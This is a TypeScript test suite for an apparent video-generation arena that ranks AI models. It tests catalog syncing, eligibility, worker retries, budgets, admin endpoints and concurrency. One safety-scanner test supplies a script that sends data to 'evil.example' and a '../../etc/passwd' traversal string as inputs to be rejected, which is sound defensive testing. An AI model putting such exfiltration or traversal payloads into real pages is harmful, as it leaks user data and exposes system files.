import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import {
  ApiCatalogAdapter,
  bootstrapInitialPool,
  buildApp,
  CapabilityChecker,
  CatalogSyncService,
  createBattle,
  createUlid,
  evaluateAndEnqueueReplenishment,
  GenerationWorker,
  KaggleLeaderboardAdapter,
  LlmProviderError,
  loadConfig,
  ModelAliasRegistry,
  nowIso,
  openDatabase,
  parseKaggleLeaderboardPayload,
  RenderPipelineError,
  retryGenerationJob,
  scanGeneratedSourceSafety,
  submitBattleVote,
  type HyperframesRenderer,
  type LlmProviderAdapter,
  type ModelSourceAdapter,
} from '@hma/api';
import { DEFAULT_VIDEO_SPEC } from '@hma/shared';

describe('Model catalog, eligibility, async worker, and migration invariants', () => {
  let tempDir: string;
  let dbPath: string;
  let mediaDir: string;
  let generationsDir: string;

  beforeEach(() => {
    tempDir = fs.mkdtempSync(path.join(os.tmpdir(), 'hma-cat-test-'));
    dbPath = path.join(tempDir, 'arena.sqlite');
    mediaDir = path.join(tempDir, 'media');
    generationsDir = path.join(tempDir, 'generations');
  });

  afterEach(() => {
    fs.rmSync(tempDir, { recursive: true, force: true });
  });

  it('computes strict API ∩ Kaggle ∩ ApprovedAlias ∩ Capability intersection, preserves stale snapshots on error, and handles model retirement without erasing history', async () => {
    const config = loadConfig({
      databasePath: dbPath,
      mediaDir,
      generationsDir,
      voterHashSalt: 'catalog-salt',
      adminToken: 'admin-token',
      initialPoolSize: 2,
      kaggleSources: [
        { ownerSlug: 'heygen', benchmarkSlug: 'code2video-arena', versionNumber: 1, name: 'Kaggle Arena' },
      ],
    });
    const db = openDatabase({ databasePath: dbPath, config });

    let failKaggle = false;
    let kaggleModels = [
      {
        externalModelId: 'anthropic/claude-sonnet-4.5',
        displayName: 'Claude Sonnet 4.5',
        raw: { modelVersionSlug: 'claude-sonnet-4-5' },
      },
      {
        externalModelId: 'mystery-fuzzy-model-x',
        displayName: 'Mystery Fuzzy Model X',
        raw: { modelVersionSlug: 'mystery-fuzzy-model-x' },
      },
      {
        externalModelId: 'kaggle-only/exclusive-model',
        displayName: 'Kaggle Only Model',
        raw: { modelVersionSlug: 'kaggle-only' },
      },
    ];

    const openRouterMock: ModelSourceAdapter = {
      sourceType: 'openrouter_catalog',
      async fetchSnapshot() {
        return {
          sourceUrl: 'https://openrouter.ai/api/v1/models',
          rawTitle: 'OpenRouter Mock',
          snapshotHash: 'or-hash-1',
          observations: [
            {
              externalModelId: 'anthropic/claude-sonnet-4.5',
              displayName: 'Claude Sonnet 4.5',
              provider: 'openrouter',
              apiModelId: 'anthropic/claude-sonnet-4.5',
              outputModalities: ['text'],
              isRouterAlias: false,
              isCallable: true,
              raw: {
                id: 'anthropic/claude-sonnet-4.5',
                architecture: { input_modalities: ['text'], output_modalities: ['text'] },
              },
            },
            {
              externalModelId: 'openai/gpt-5.5',
              displayName: 'GPT-5.5',
              provider: 'openrouter',
              apiModelId: 'openai/gpt-5.5',
              outputModalities: ['text'],
              isRouterAlias: false,
              isCallable: true,
              raw: {
                id: 'openai/gpt-5.5',
                architecture: { input_modalities: ['text'], output_modalities: ['text'] },
              },
            },
            {
              externalModelId: 'openrouter/free',
              displayName: 'Free Models Router',
              provider: 'openrouter',
              apiModelId: 'openrouter/free',
              outputModalities: ['text'],
              isRouterAlias: true,
              isCallable: false,
              raw: {
                id: 'openrouter/free',
                architecture: { input_modalities: ['text'], output_modalities: ['text'] },
              },
            },
            {
              externalModelId: 'black-forest-labs/flux-pro',
              displayName: 'Flux Pro Image',
              provider: 'openrouter',
              apiModelId: 'black-forest-labs/flux-pro',
              outputModalities: ['image'],
              isRouterAlias: false,
              isCallable: false,
              raw: {
                id: 'black-forest-labs/flux-pro',
                architecture: { input_modalities: ['text'], output_modalities: ['image'] },
              },
            },
            {
              externalModelId: 'api-only/never-on-kaggle',
              displayName: 'API Only Model',
              provider: 'openrouter',
              apiModelId: 'api-only/never-on-kaggle',
              outputModalities: ['text'],
              isRouterAlias: false,
              isCallable: true,
              raw: {
                id: 'api-only/never-on-kaggle',
                architecture: { input_modalities: ['text'], output_modalities: ['text'] },
              },
            },
          ],
        };
      },
    };

    const kaggleMock: ModelSourceAdapter = {
      sourceType: 'kaggle_benchmark',
      async fetchSnapshot() {
        if (failKaggle) {
          throw new Error('503 Kaggle temporarily unavailable');
        }
        return {
          sourceUrl: 'https://www.kaggle.com/api/v1/benchmarks/heygen/code2video-arena/leaderboard',
          rawTitle: 'Kaggle Mock',
          snapshotHash: `kg-hash-${kaggleModels.length}`,
          observations: kaggleModels,
        };
      },
    };

    let probeRateLimit = false;
    const probeLlm: LlmProviderAdapter = {
      providerName: 'openrouter',
      async generate({ modelId }) {
        if (probeRateLimit) {
          throw new LlmProviderError('Rate limited', 'transient_rate_limit', 429);
        }
        return {
          rawText: `\`\`\`html\n<div id="root" data-duration="1">ok ${modelId}</div>\n\`\`\``,
          requestId: 'probe-1',
          usage: { promptTokens: 20, completionTokens: 15, totalTokens: 35 },
          costUsd: 0.0001,
        };
      },
    };

    try {
      const syncService = new CatalogSyncService(db, config, {
        openrouter_catalog: openRouterMock,
        kaggle_benchmark: kaggleMock,
      });
      const checker = new CapabilityChecker(db, probeLlm);

      // 1. Initial sync without capability probe: none eligible yet until capability passes
      const res1 = await syncService.syncAllSources({ runCapabilityProbes: false });
      expect(res1.eligibleCount).toBe(0);
      // Both mystery-fuzzy-model-x and kaggle-only/exclusive-model lack exact API matches -> pending review!
      expect(res1.pendingAliasCount).toBe(2);

      // Check router & image-only models were marked failed during prescreen/sync
      const freeRow = db
        .prepare<[string], { capability_status: string; is_eligible: number }>(
          'SELECT capability_status, is_eligible FROM model_catalog WHERE canonical_model_id = ?',
        )
        .get('openrouter/free')!;
      expect(freeRow.capability_status).toBe('failed');
      expect(freeRow.is_eligible).toBe(0);

      const fluxRow = db
        .prepare<[string], { capability_status: string; is_eligible: number }>(
          'SELECT capability_status, is_eligible FROM model_catalog WHERE canonical_model_id = ?',
        )
        .get('black-forest-labs/flux-pro')!;
      expect(fluxRow.capability_status).toBe('failed');
      expect(fluxRow.is_eligible).toBe(0);

      // 2. Transient 429 during capability probe sets 'temporarily_unavailable', NOT 'failed'
      probeRateLimit = true;
      const rateProbe = await checker.checkModelCapability('anthropic/claude-sonnet-4.5');
      expect(rateProbe.status).toBe('temporarily_unavailable');

      // 3. Successful capability probe makes intersection (Claude Sonnet 4.5) eligible!
      probeRateLimit = false;
      const res2 = await syncService.syncAllSources({
        runCapabilityProbes: true,
        capabilityChecker: checker,
      });
      expect(res2.eligibleCount).toBe(1);

      const claudeCat = db
        .prepare<[string], { is_eligible: number }>(
          'SELECT is_eligible FROM model_catalog WHERE canonical_model_id = ?',
        )
        .get('anthropic/claude-sonnet-4.5')!;
      expect(claudeCat.is_eligible).toBe(1);

      // API-only and Kaggle-only models MUST remain ineligible
      const apiOnlyCat = db
        .prepare<[string], { is_eligible: number }>(
          'SELECT is_eligible FROM model_catalog WHERE canonical_model_id = ?',
        )
        .get('api-only/never-on-kaggle')!;
      expect(apiOnlyCat.is_eligible).toBe(0);

      // 4. Approve pending alias 'mystery-fuzzy-model-x' -> 'openai/gpt-5.5' -> GPT-5.5 becomes eligible!
      const pendingAlias = db
        .prepare<[], { id: string }>(
          `SELECT id FROM model_aliases WHERE external_model_id = 'mystery-fuzzy-model-x'`,
        )
        .get()!;
      new ModelAliasRegistry(db).reviewAlias(pendingAlias.id, {
        canonicalModelId: 'openai/gpt-5.5',
        reviewStatus: 'approved',
      });
      const res3 = syncService.recomputeEligibilityFromLatestSnapshots();
      expect(res3.eligibleCount).toBe(2);

      // 5. Kaggle source temporary failure -> preserves last snapshot & marks source stale (still 2 eligible!)
      failKaggle = true;
      const resStale = await syncService.syncAllSources({ runCapabilityProbes: false });
      expect(resStale.eligibleCount).toBe(2);
      const kgSrc = db
        .prepare<[], { is_stale: number }>(
          `SELECT is_stale FROM model_sources WHERE source_type = 'kaggle_benchmark'`,
        )
        .get()!;
      expect(kgSrc.is_stale).toBe(1);

      // 6. Model removed from Kaggle -> retired (no new jobs, historical videos/battles/votes preserved!)
      failKaggle = false;
      // Give both eligible models a ready video and run a real battle + vote first
      const worker = new GenerationWorker(db, config, {
        llmProvider: {
          providerName: 'openrouter',
          async generate({ modelId }) {
            return {
              rawText: `\`\`\`html\n<!doctype html><html><body><div id="scene" data-duration="15">${modelId}</div></body></html>\n\`\`\``,
              requestId: 'gen-1',
              usage: { promptTokens: 100, completionTokens: 200, totalTokens: 300 },
              costUsd: 0.01,
            };
          },
        },
        renderer: {
          async renderProject({ outputMp4Path }) {
            fs.mkdirSync(path.dirname(outputMp4Path), { recursive: true });
            fs.writeFileSync(outputMp4Path, Buffer.from('mp4-bytes'));
            return {
              hyperframesVersion: '0.10.1',
              probed: {
                width: 1920,
                height: 1080,
                fps: 30,
                durationMs: 15000,
                codec: 'h264',
                hasAudio: false,
                fileSizeBytes: 9,
                sha256: `sha-${path.basename(outputMp4Path)}`,
                formatTags: {},
              },
            };
          },
        },
      });
      bootstrapInitialPool(db, config);
      await worker.runSingleTick();
      await worker.runSingleTick();

      const battleCreated = createBattle(db, config, {
        scope: 'real',
        idempotencyKey: 'retire-test-battle-1',
        triggerReplenishment: false,
      });
      submitBattleVote(db, config, battleCreated.battle.battleId, {
        choice: 'A_WIN',
        voterToken: 'retire_voter_token_123',
        idempotencyKey: 'retire-vote-1',
      });

      // Now remove GPT-5.5 from Kaggle candidate list
      kaggleModels = [kaggleModels[0]!];
      const resRetired = await syncService.syncAllSources({ runCapabilityProbes: false });
      expect(resRetired.eligibleCount).toBe(1);

      const gptCatalog = db
        .prepare<[string], { is_eligible: number; retired_at: string | null }>(
          'SELECT is_eligible, retired_at FROM model_catalog WHERE canonical_model_id = ?',
        )
        .get('openai/gpt-5.5')!;
      expect(gptCatalog.is_eligible).toBe(0);
      expect(gptCatalog.retired_at).not.toBeNull();

      // Historical vote & rating event for GPT-5.5 remain intact!
      const votesCount = db.prepare<[], { cnt: number }>('SELECT COUNT(*) AS cnt FROM votes').get()!.cnt;
      expect(votesCount).toBe(1);

      // Scheduler will NOT enqueue any new job for retired GPT-5.5
      const prompt = db.prepare<[], { id: string; version: string }>('SELECT id, version FROM prompts LIMIT 1').get()!;
      const sched = evaluateAndEnqueueReplenishment(db, config, {
        promptId: prompt.id,
        promptVersion: prompt.version,
        maxToEnqueue: 2,
      });
      for (const jid of sched.enqueuedJobIds) {
        const job = db
          .prepare<[string], { canonical_model_id: string }>(
            'SELECT canonical_model_id FROM generation_jobs WHERE id = ?',
          )
          .get(jid)!;
        expect(job.canonical_model_id).not.toBe('openai/gpt-5.5');
      }
    } finally {
      db.close();
    }
  });

  it('reuses saved HTML source on render retry without calling LLM again, recovers expired worker leases, and enforces budget/pause limits', async () => {
    const config = loadConfig({
      databasePath: dbPath,
      mediaDir,
      generationsDir,
      voterHashSalt: 'worker-salt',
      adminToken: 'worker-admin',
      initialPoolSize: 2,
      dailyJobLimit: 3,
      dailyBudgetUsd: 0.05,
      maxPendingJobs: 4,
      maxGenerationRetries: 2,
    });
    const db = openDatabase({ databasePath: dbPath, config });

    try {
      const now = nowIso();
      db.prepare(
        `INSERT INTO model_catalog (
          canonical_model_id, display_name, provider, api_model_id,
          capability_status, is_manually_excluded, is_eligible, first_eligible_at, created_at, updated_at
        ) VALUES ('org/model-one', 'Model One', 'openrouter', 'org/model-one', 'passed', 0, 1, ?, ?, ?)`,
      ).run(now, now, now);

      const prompt = db.prepare<[], { id: string; version: string }>('SELECT id, version FROM prompts LIMIT 1').get()!;

      let llmCalls = 0;
      let renderCalls = 0;
      let shouldFailRender = true;

      const llmProvider: LlmProviderAdapter = {
        providerName: 'openrouter',
        async generate() {
          llmCalls += 1;
          return {
            rawText:
              '```html\n<!doctype html><html><body><div id="root" data-duration="15">Harmonic Mean</div></body></html>\n```',
            requestId: `req-${llmCalls}`,
            usage: { promptTokens: 50, completionTokens: 100, totalTokens: 150 },
            costUsd: 0.01,
          };
        },
      };

      const renderer: HyperframesRenderer = {
        async renderProject({ sourceFile, outputMp4Path }) {
          renderCalls += 1;
          expect(fs.existsSync(sourceFile)).toBe(true);
          if (shouldFailRender) {
            throw new RenderPipelineError('rendering', 'Transient Chromium crash', true);
          }
          fs.mkdirSync(path.dirname(outputMp4Path), { recursive: true });
          fs.writeFileSync(outputMp4Path, Buffer.from('valid-mp4-data'));
          return {
            hyperframesVersion: '0.10.1',
            probed: {
              ...DEFAULT_VIDEO_SPEC,
              durationMs: 15000,
              codec: 'h264',
              hasAudio: false,
              fileSizeBytes: 14,
              sha256: 'abc123',
              formatTags: {},
            },
          };
        },
      };

      const worker = new GenerationWorker(db, config, { llmProvider, renderer });

      // Enqueue 1 job
      const enq1 = evaluateAndEnqueueReplenishment(db, config, {
        promptId: prompt.id,
        promptVersion: prompt.version,
        triggerBattleId: 'battle-trigger-1',
      });
      expect(enq1.enqueuedJobIds).toHaveLength(1);
      const jobId = enq1.enqueuedJobIds[0]!;

      // Attempt 1: LLM succeeds, render fails -> job returns to queued with next_retry_at
      const tick1 = await worker.runSingleTick();
      expect(tick1.processed).toBe(true);
      expect(tick1.calledLlm).toBe(true);
      expect(tick1.calledRenderer).toBe(true);
      expect(tick1.finalStatus).toBe('queued');
      expect(llmCalls).toBe(1);
      expect(renderCalls).toBe(1);

      // Force next_retry_at to past (or use admin retryGenerationJob) and allow render to succeed
      retryGenerationJob(db, jobId);
      shouldFailRender = false;

      // Attempt 2: MUST NOT call LLM again! Must reuse saved source!
      const tick2 = await worker.runSingleTick();
      expect(tick2.processed).toBe(true);
      expect(tick2.calledLlm).toBe(false);
      expect(tick2.calledRenderer).toBe(true);
      expect(tick2.finalStatus).toBe('ready');
      expect(llmCalls).toBe(1);
      expect(renderCalls).toBe(2);

      // Lease expiry recovery test: insert a stuck generating job whose lease expired
      const stuckId = createUlid();
      const expiredIso = new Date(Date.now() - 60_000).toISOString();
      db.prepare(
        `INSERT INTO generation_jobs (
          id, request_key, canonical_model_id, prompt_id, prompt_version,
          generation_profile_id, render_profile_version, status, attempt_count,
          max_attempts, lease_owner, lease_expires_at, is_demo, created_at, updated_at
        ) VALUES (?, 'stuck-req-1', 'org/model-one', ?, ?, 'hf-html-v1', ?, 'generating', 1, 3, 'dead-worker', ?, 0, ?, ?)`,
      ).run(stuckId, prompt.id, prompt.version, config.renderProfileVersion, expiredIso, now, now);

      const recovered = worker.recoverExpiredLeases();
      expect(recovered).toBe(1);
      const stuckRow = db
        .prepare<[string], { status: string; lease_owner: string | null }>(
          'SELECT status, lease_owner FROM generation_jobs WHERE id = ?',
        )
        .get(stuckId)!;
      expect(stuckRow.status).toBe('queued');
      expect(stuckRow.lease_owner).toBeNull();

      // Budget exhaustion blocks further enqueueing
      db.prepare(`UPDATE generations SET cost_estimate_usd = 0.06 WHERE id IS NOT NULL`).run();
      const overBudget = evaluateAndEnqueueReplenishment(db, config, {
        promptId: prompt.id,
        promptVersion: prompt.version,
        triggerBattleId: 'battle-trigger-2',
      });
      expect(overBudget.enqueuedJobIds).toHaveLength(0);
      expect(overBudget.skippedReason).toBe('daily_budget_reached');

      // Pause switch stops worker & scheduler
      const { app } = await buildApp({ db, config });
      try {
        const pauseRes = await app.inject({
          method: 'PATCH',
          url: '/api/admin/controls',
          headers: { authorization: 'Bearer worker-admin' },
          payload: { generationPaused: true },
        });
        expect(pauseRes.statusCode).toBe(200);
        expect(pauseRes.json().generationPaused).toBe(true);

        const pausedEnq = evaluateAndEnqueueReplenishment(db, config, {
          promptId: prompt.id,
          promptVersion: prompt.version,
          triggerBattleId: 'battle-trigger-3',
        });
        expect(pausedEnq.enqueuedJobIds).toHaveLength(0);
        expect(pausedEnq.skippedReason).toBe('generation_paused');
      } finally {
        await app.close();
      }
    } finally {
      db.close();
    }
  });

  it('rejects unsafe generated HTML and preserves existing data/arena.sqlite rows during v2 migration', () => {
    const unsafe = scanGeneratedSourceSafety(
      '<html><script>fetch("https://evil.example/leak");</script></html>',
    );
    expect(unsafe.safe).toBe(false);

    const traversal = scanGeneratedSourceSafety('<html><body>../../etc/passwd</body></html>');
    expect(traversal.safe).toBe(false);

    const clean = scanGeneratedSourceSafety(
      '<!doctype html><html><body><div id="root" data-duration="15">H=2ab/(a+b)</div></body></html>',
    );
    expect(clean.safe).toBe(true);

    // Copy existing workspace data/arena.sqlite (v1) into temp and migrate to v2 without losing any rows!
    const sourceDb = path.resolve(process.cwd(), 'data', 'arena.sqlite');
    if (fs.existsSync(sourceDb)) {
      const migratedCopy = path.join(tempDir, 'migrated-copy.sqlite');
      fs.copyFileSync(sourceDb, migratedCopy);
      const db = openDatabase({ databasePath: migratedCopy });
      try {
        const modelCount = db.prepare<[], { cnt: number }>('SELECT COUNT(*) AS cnt FROM models').get()!.cnt;
        const videoCount = db.prepare<[], { cnt: number }>('SELECT COUNT(*) AS cnt FROM videos').get()!.cnt;
        const poolCount = db.prepare<[], { cnt: number }>('SELECT COUNT(*) AS cnt FROM video_pool').get()!.cnt;
        expect(modelCount).toBeGreaterThanOrEqual(4);
        expect(videoCount).toBeGreaterThanOrEqual(8);
        expect(poolCount).toBe(videoCount);
      } finally {
        db.close();
      }
    }
  });

  it('parses OpenRouter & Kaggle API payloads accurately and serves authenticated admin endpoints + concurrent battle creation + SQLite backup', async () => {
    const mockOpenRouterPayload = {
      data: [
        {
          id: 'anthropic/claude-sonnet-4.5',
          name: 'Claude Sonnet 4.5',
          context_length: 200000,
          architecture: {
            modality: 'text->text',
            input_modalities: ['text'],
            output_modalities: ['text'],
          },
          pricing: { prompt: '0.000003', completion: '0.000015' },
          endpoints: ['/api/v1/chat/completions'],
        },
        {
          id: 'openrouter/auto',
          name: 'Auto Router',
          architecture: { modality: 'text->text', output_modalities: ['text'] },
        },
      ],
    };

    const mockKagglePayload = {
      rows: [
        {
          modelVersionName: 'Claude Sonnet 4.5',
          modelVersionSlug: 'anthropic/claude-sonnet-4.5',
          modelVersionConfigNameNullable: 'Claude Sonnet 4.5 High Reasoning',
          modelVersionConfigSlugNullable: 'claude-sonnet-4-5-high-reasoning',
          candidateClass: 'modelVersionConfig',
        },
      ],
    };

    const orAdapter = new ApiCatalogAdapter({
      fetchImpl: (async () =>
        new Response(JSON.stringify(mockOpenRouterPayload), {
          status: 200,
          headers: { 'content-type': 'application/json' },
        })) as typeof fetch,
    });
    const orRes = await orAdapter.fetchSnapshot({
      id: 's1',
      sourceType: 'openrouter_catalog',
      name: 'OR',
      config: {},
      enabled: true,
    });
    expect(orRes.observations).toHaveLength(2);
    expect(orRes.observations[0]!.isCallable).toBe(true);
    expect(orRes.observations[1]!.isRouterAlias).toBe(true);
    expect(orRes.observations[1]!.isCallable).toBe(false);

    const kgParsed = parseKaggleLeaderboardPayload(JSON.stringify(mockKagglePayload));
    expect(kgParsed).toHaveLength(1);
    expect(kgParsed[0]!.externalModelId).toBe('claude-sonnet-4-5-high-reasoning');
    expect(kgParsed[0]!.entrantConfigId).toBe('claude-sonnet-4-5-high-reasoning');

    const kgAdapter = new KaggleLeaderboardAdapter({
      fetchImpl: (async () =>
        new Response(JSON.stringify(mockKagglePayload), {
          status: 200,
          headers: { 'content-type': 'application/json' },
        })) as typeof fetch,
    });
    const kgRes = await kgAdapter.fetchSnapshot({
      id: 'k1',
      sourceType: 'kaggle_benchmark',
      name: 'KG',
      config: { ownerSlug: 'heygen', benchmarkSlug: 'code2video-arena' },
      enabled: true,
    });
    expect(kgRes.observations).toHaveLength(1);

    const backupDir = path.join(tempDir, 'backups');
    const config = loadConfig({
      databasePath: dbPath,
      mediaDir,
      generationsDir,
      backupDir,
      voterHashSalt: 'admin-http-salt',
      adminToken: 'super-secret-admin-tok',
      openrouterApiKey: 'sk-or-test-key',
      initialPoolSize: 2,
      nodeEnv: 'test',
    });

    const { app, db } = await buildApp({
      config,
      llmProvider: {
        providerName: 'openrouter',
        async generate({ modelId }) {
          return {
            rawText: `\`\`\`html\n<!doctype html><html><body><div id="scene" data-duration="15">${modelId}</div></body></html>\n\`\`\``,
            requestId: 'admin-gen',
            usage: { promptTokens: 40, completionTokens: 80, totalTokens: 120 },
            costUsd: 0.005,
          };
        },
      },
      renderer: {
        async renderProject({ outputMp4Path }) {
          fs.mkdirSync(path.dirname(outputMp4Path), { recursive: true });
          fs.writeFileSync(outputMp4Path, Buffer.from('mp4-ok'));
          return {
            hyperframesVersion: '0.10.1',
            probed: {
              ...DEFAULT_VIDEO_SPEC,
              durationMs: 15000,
              codec: 'h264',
              hasAudio: false,
              fileSizeBytes: 6,
              sha256: `sha-${path.basename(outputMp4Path)}`,
              formatTags: {},
            },
          };
        },
      },
    });

    try {
      // Unauthenticated admin request blocked
      const unauth = await app.inject({ method: 'GET', url: '/api/admin/pool' });
      expect(unauth.statusCode).toBe(401);

      // Authenticated admin endpoints return structured JSON
      const headers = { authorization: 'Bearer super-secret-admin-tok' };
      expect((await app.inject({ method: 'GET', url: '/api/admin/models', headers })).statusCode).toBe(200);
      expect((await app.inject({ method: 'GET', url: '/api/admin/pool', headers })).statusCode).toBe(200);
      expect((await app.inject({ method: 'GET', url: '/api/admin/generation-jobs', headers })).statusCode).toBe(200);
      expect((await app.inject({ method: 'GET', url: '/api/admin/sampling', headers })).statusCode).toBe(200);

      // Admin Kaggle import + backup works cleanly
      const kgImportRes = await app.inject({
        method: 'POST',
        url: '/api/admin/sources/kaggle-import',
        headers,
        payload: { payload: mockKagglePayload, title: 'Unit Import' },
      });
      expect(kgImportRes.statusCode).toBe(200);
      expect(kgImportRes.json().pendingAliasCount).toBeGreaterThanOrEqual(1);

      const backupRes = await app.inject({
        method: 'POST',
        url: '/api/admin/backup',
        headers,
      });
      expect(backupRes.statusCode).toBe(200);
      expect(backupRes.json().ok).toBe(true);
      expect(backupRes.json().sizeBytes).toBeGreaterThan(0);

      // Seed 2 models and fire concurrent POST /api/battles -> verify counts stay exact
      const now = nowIso();
      for (const slug of ['concurrent/m1', 'concurrent/m2']) {
        const mId = createUlid();
        const gId = createUlid();
        const vId = createUlid();
        fs.mkdirSync(mediaDir, { recursive: true });
        fs.writeFileSync(path.join(mediaDir, `${vId}.mp4`), Buffer.from('mp4'));
        db.prepare(
          `INSERT INTO models (id, provider, provider_model_id, display_name, canonical_model_id, is_active, is_demo, created_at)
           VALUES (?, 'openrouter', ?, ?, ?, 1, 0, ?)`,
        ).run(mId, slug, slug, slug, now);
        db.prepare(
          `INSERT INTO generations (id, model_id, prompt_id, status, is_demo, canonical_model_id, prompt_version, created_at, rendered_at)
           VALUES (?, ?, (SELECT id FROM prompts LIMIT 1), 'rendered', 0, ?, 'v1.0.0', ?, ?)`,
        ).run(gId, mId, slug, now, now);
        db.prepare(
          `INSERT INTO videos (id, generation_id, video_path, duration_ms, width, height, fps, sha256, file_size_bytes, renderer_version, is_eligible, is_demo, created_at)
           VALUES (?, ?, ?, 15000, 1920, 1080, 30, 'hash', 3, 'hf', 1, 0, ?)`,
        ).run(vId, gId, `${vId}.mp4`, now);
        db.prepare(
          `INSERT INTO video_pool (id, video_id, generation_id, canonical_model_id, prompt_version, render_profile_version, status, video_hash, file_path, duration_ms, width, height, fps, is_demo, created_at)
           VALUES (?, ?, ?, ?, 'v1.0.0', ?, 'ready', 'hash', ?, 15000, 1920, 1080, 30, 0, ?)`,
        ).run(createUlid(), vId, gId, slug, config.renderProfileVersion, `${vId}.mp4`, now);
      }

      const concurrentReqs = await Promise.all(
        Array.from({ length: 5 }, (_, idx) =>
          app.inject({
            method: 'POST',
            url: '/api/battles',
            payload: { scope: 'real', idempotencyKey: `conc-battle-${idx}-1234` },
          }),
        ),
      );
      for (const r of concurrentReqs) {
        expect(r.statusCode).toBe(201);
        expect(r.body).not.toContain('sk-or-test-key');
        expect(r.body).not.toContain('concurrent/m1');
        expect(r.body).not.toContain('concurrent/m2');
      }

      const totalAssigned = db
        .prepare<[], { sum: number }>(
          'SELECT SUM(assigned_battle_uses) AS sum FROM video_pool WHERE is_demo = 0',
        )
        .get()!.sum;
      expect(totalAssigned).toBe(10); // 5 battles * 2 sides
    } finally {
      await app.close();
    }
  });
});
